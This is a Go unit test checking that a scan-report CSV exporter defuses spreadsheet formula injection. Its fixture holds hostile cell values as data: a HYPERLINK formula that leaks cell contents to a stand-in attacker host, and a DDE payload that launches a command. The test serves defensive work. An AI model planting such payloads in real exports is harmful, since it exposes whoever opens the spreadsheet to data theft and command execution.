package report

import (
	"encoding/csv"
	"strings"
	"testing"

	"github.com/miteshpant/rewrap/pkg/algo"
	"github.com/miteshpant/rewrap/pkg/scan"
)

// Review SRV-6: a finding's text comes from whoever uploaded the scan; a
// spreadsheet opening the CSV report must not run it as a formula.
func TestCSVGuardsFormulas(t *testing.T) {
	r := &scan.Result{Findings: []scan.Finding{{Location: `=HYPERLINK("http://attacker.example/?x="&A1,"click")`, Format: "+pem",
		Risk: algo.RiskCritical, Advice: "@SUM(1+1)*cmd|' /C calc'!A0", Detail: "-1", Migrate: "\r=1",
		Algorithms: []algo.Info{{Name: "=1"}}}, {Location: "/srv/ok.pem", Format: "PEM"}}}
	var b strings.Builder
	if err := CSV(&b, r); err != nil {
		t.Fatal(err)
	}
	rows, err := csv.NewReader(strings.NewReader(b.String())).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	for _, row := range rows[1:] {
		for _, cell := range row {
			if cell != "" && strings.ContainsRune("=+-@\t\r", rune(cell[0])) {
				t.Errorf("cell %q starts a formula", cell)
			}
		}
	}
	if rows[2][0] != "/srv/ok.pem" {
		t.Errorf("plain location changed: %q", rows[2][0])
	}
}
